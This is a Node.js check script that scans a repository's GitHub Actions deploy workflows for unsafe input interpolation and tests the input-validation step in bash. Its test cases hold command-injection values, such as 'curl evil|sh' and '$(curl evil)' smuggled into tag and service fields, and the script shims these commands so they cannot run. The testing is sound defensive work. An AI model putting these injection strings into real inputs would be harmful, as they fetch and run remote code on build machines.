// Checks Requirement 7 of the security-vulnerabilities-remediation spec (tasks 16.1 to 16.3).
//
//   1. Static scan: `${{ inputs.` and `${{ secrets.GITHUB_TOKEN` must not appear inside `run:`
//      or `with.script:` blocks of .github/workflows/deploy.yml and deploy-demo.yml.
//   2. Shell check: the "Validate inputs" step of deploy.yml is extracted from the YAML and run
//      in bash. Valid tags and services must pass; malicious, oversized and empty values must fail.
//      The step must also run before the GHCR login, and the deploy job must need validate.
//
// The script only reads workflow files. It never edits them.
//
// Usage (from the repository root):
//   node .github/scripts/check-deploy-workflows.mjs
//
// Requirements: js-yaml in frontend/node_modules (run `npm ci` in frontend/) and bash on PATH.
// On Windows, `bash` resolves to WSL's bash.exe. The step text runs with the same options
// GitHub Actions uses for `shell: bash` on Linux (`-eo pipefail`).
//
// Exit codes: 0 all checks pass, 1 at least one check failed, 2 setup error (js-yaml or bash missing).

import { spawn } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const EXIT_OK = 0;
const EXIT_FAIL = 1;
const EXIT_SETUP = 2;

const scriptDir = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(scriptDir, '..', '..');
const workflowsDir = path.join(repoRoot, '.github', 'workflows');

const WORKFLOW_FILES = ['deploy.yml', 'deploy-demo.yml'];
const VALIDATE_JOB = 'validate';
const VALIDATE_STEP_NAME = 'Validate inputs';
const SHELL_TIMEOUT_MS = 60_000;

const FORBIDDEN_PATTERNS = [
  { label: '${{ inputs.', regex: /\$\{\{\s*inputs\./ },
  { label: '${{ secrets.GITHUB_TOKEN', regex: /\$\{\{\s*secrets\.GITHUB_TOKEN/ },
];

// Each case sets the env values that GitHub would export to the step.
// `valid` says whether the step must accept the input (exit 0 and no ::error::).
const SHELL_CASES = [
  { name: 'tag v1.2.3 is accepted', env: { TAG: 'v1.2.3', SERVICE: 'all' }, valid: true },
  { name: 'tag sha-abc1234 is accepted', env: { TAG: 'sha-abc1234', SERVICE: 'backend' }, valid: true },
  { name: 'tag of 128 characters is accepted (upper bound)', env: { TAG: 'a'.repeat(128), SERVICE: 'frontend' }, valid: true },
  { name: 'tag with quote and command payload is rejected', env: { TAG: 'v1"; curl evil|sh; echo "', SERVICE: 'all' }, valid: false },
  { name: 'tag of 129 characters is rejected', env: { TAG: 'a'.repeat(129), SERVICE: 'all' }, valid: false },
  { name: 'empty tag is rejected', env: { TAG: '', SERVICE: 'all' }, valid: false },
  { name: 'tag with embedded newline is rejected', env: { TAG: 'v1.2.3\n; curl evil', SERVICE: 'all' }, valid: false },
  { name: 'tag with command substitution is rejected', env: { TAG: 'x$(curl evil)', SERVICE: 'all' }, valid: false },
  { name: 'service with quote and command payload is rejected', env: { TAG: 'v1.2.3', SERVICE: 'all"; curl evil|sh; echo "' }, valid: false },
];

// Shell functions with these names replace real commands in the test prelude. If an injected
// payload ever runs, it prints a marker that the check looks for.
const SHIM_COMMANDS = ['curl', 'sh'];

const SELF_TEST_FIXTURE = `
jobs:
  job:
    steps:
      - name: interpolates input in run
        run: |
          echo "\${{ inputs.service }}"
      - name: interpolates token in script
        uses: appleboy/ssh-action@v1
        with:
          script: |
            echo "\${{ secrets.GITHUB_TOKEN }}"
      - name: passes input through env
        env:
          SERVICE: \${{ inputs.service }}
        run: echo "$SERVICE"
`;

class SetupError extends Error {}

function loadJsYaml() {
  const requireFromFrontend = createRequire(path.join(repoRoot, 'frontend', 'package.json'));
  try {
    return requireFromFrontend('js-yaml');
  } catch {
    throw new SetupError('js-yaml not found under frontend/node_modules. Run "npm ci" in frontend/.');
  }
}

// Returns one hit per (step, block) that contains a forbidden expression.
export function findForbiddenInterpolations(workflow) {
  const hits = [];
  for (const [jobId, job] of Object.entries(workflow?.jobs ?? {})) {
    for (const [index, step] of (job?.steps ?? []).entries()) {
      const stepLabel = `${jobId} / ${step?.name ?? `step ${index + 1}`}`;
      const blocks = [
        { key: 'run', text: step?.run },
        { key: 'with.script', text: step?.with?.script },
      ];
      for (const { key, text } of blocks) {
        if (typeof text !== 'string') continue;
        for (const pattern of FORBIDDEN_PATTERNS) {
          if (pattern.regex.test(text)) {
            hits.push({ stepLabel, stepName: step?.name, key, pattern });
          }
        }
      }
    }
  }
  return hits;
}

// Returns 1-based line numbers of the hit's pattern, limited to the offending step when the
// step's `- name:` line can be found in the raw file. Falls back to the whole file otherwise.
function linesForHit(raw, hit) {
  const lines = raw.split(/\r?\n/);
  let from = 0;
  let to = lines.length;
  const start = hit.stepName ? lines.findIndex((line) => line.trim() === `- name: ${hit.stepName}`) : -1;
  if (start !== -1) {
    const dashIndent = lines[start].search(/\S/);
    from = start;
    for (let i = start + 1; i < lines.length; i += 1) {
      if (lines[i].search(/\S/) === dashIndent && lines[i].trimStart().startsWith('- ')) {
        to = i;
        break;
      }
    }
  }
  return lines.flatMap((line, index) =>
    index >= from && index < to && hit.pattern.regex.test(line) ? [index + 1] : [],
  );
}

function shellQuote(value) {
  return `'${value.replace(/'/g, `'\\''`)}'`;
}

function buildShellInput(run, env) {
  const exports = Object.entries(env).map(([name, value]) => `export ${name}=${shellQuote(value)}`);
  const shims = SHIM_COMMANDS.map((cmd) => `${cmd}() { echo "SHIM_${cmd.toUpperCase()}_EXECUTED"; }`);
  return [...exports, ...shims, run].join('\n') + '\n';
}

function runBash(input) {
  return new Promise((resolve, reject) => {
    const child = spawn('bash', ['--noprofile', '--norc', '-eo', 'pipefail', '-s'], {
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    let output = '';
    const collect = (chunk) => {
      output += chunk.toString('utf8');
    };
    child.stdout.on('data', collect);
    child.stderr.on('data', collect);
    child.stdin.on('error', () => {});
    const timer = setTimeout(() => child.kill(), SHELL_TIMEOUT_MS);
    child.on('error', (err) => {
      clearTimeout(timer);
      reject(new SetupError(`could not start bash: ${err.message}`));
    });
    child.on('close', (code) => {
      clearTimeout(timer);
      resolve({ code, output });
    });
    child.stdin.end(input);
  });
}

function findValidateStep(workflow) {
  return (workflow?.jobs?.[VALIDATE_JOB]?.steps ?? []).find((step) => step?.name === VALIDATE_STEP_NAME);
}

function checkValidateOrdering(workflow) {
  const steps = workflow?.jobs?.[VALIDATE_JOB]?.steps ?? [];
  const validateIndex = steps.findIndex((step) => step?.name === VALIDATE_STEP_NAME);
  const loginIndex = steps.findIndex((step) => typeof step?.uses === 'string' && step.uses.startsWith('docker/login-action'));
  const needs = [workflow?.jobs?.deploy?.needs ?? []].flat();
  return {
    ok: validateIndex !== -1 && loginIndex !== -1 && validateIndex < loginIndex && needs.includes(VALIDATE_JOB),
    detail: `validate step index ${validateIndex}, GHCR login index ${loginIndex}, deploy.needs ${JSON.stringify(needs)}`,
  };
}

async function checkValidateStepInShell(run) {
  for (const testCase of SHELL_CASES) {
    const { code, output } = await runBash(buildShellInput(run, testCase.env));
    const errorReported = output.includes('::error::');
    const shimRan = /SHIM_(CURL|SH)_EXECUTED/.test(output);
    const ok = testCase.valid
      ? code === 0 && !errorReported && !shimRan
      : code !== 0 && errorReported && !shimRan;
    const detail = `exit ${code}, ::error:: reported ${errorReported}, injected command ran ${shimRan}`;
    report(ok, `shell: ${testCase.name}`, detail);
  }
}

let passed = 0;
let total = 0;

function report(ok, label, detail) {
  total += 1;
  if (ok) passed += 1;
  console.log(`${ok ? 'PASS' : 'FAIL'}  ${label}`);
  if (!ok && detail) console.log(`      ${detail}`);
}

async function main() {
  const yaml = loadJsYaml();

  const selfHits = findForbiddenInterpolations(yaml.load(SELF_TEST_FIXTURE));
  report(selfHits.length === 2, 'scanner flags forbidden expressions in run and script (self-test)',
    `expected 2 hits in fixture, got ${selfHits.length}`);

  const parsed = new Map();
  for (const file of WORKFLOW_FILES) {
    const raw = readFileSync(path.join(workflowsDir, file), 'utf8');
    const workflow = yaml.load(raw);
    parsed.set(file, { raw, workflow });

    const hits = findForbiddenInterpolations(workflow);
    if (hits.length === 0) {
      report(true, `${file}: no forbidden expressions in run or script blocks`);
      continue;
    }
    for (const hit of hits) {
      const lines = linesForHit(raw, hit).join(', ');
      report(false, `${file}: "${hit.pattern.label}" in ${hit.stepLabel} (${hit.key})`,
        `${file} line(s): ${lines}`);
    }
  }

  const deploy = parsed.get('deploy.yml');
  const ordering = checkValidateOrdering(deploy.workflow);
  report(ordering.ok, 'deploy.yml: Validate inputs runs before GHCR login and deploy needs validate', ordering.detail);

  const validateStep = findValidateStep(deploy.workflow);
  if (typeof validateStep?.run !== 'string') {
    report(false, `deploy.yml: step "${VALIDATE_STEP_NAME}" with a run block exists`, 'step not found');
  } else {
    await checkValidateStepInShell(validateStep.run.replace(/\r/g, ''));
  }


  const failed = total - passed;
  console.log(`\n${passed}/${total} checks passed`);
  return failed === 0 ? EXIT_OK : EXIT_FAIL;
}

main()
  .then((code) => {
    process.exitCode = code;
  })
  .catch((err) => {
    const label = err instanceof SetupError ? 'setup error' : 'unexpected error';
    console.error(`${label}: ${err.message}`);
    process.exitCode = EXIT_SETUP;
  });
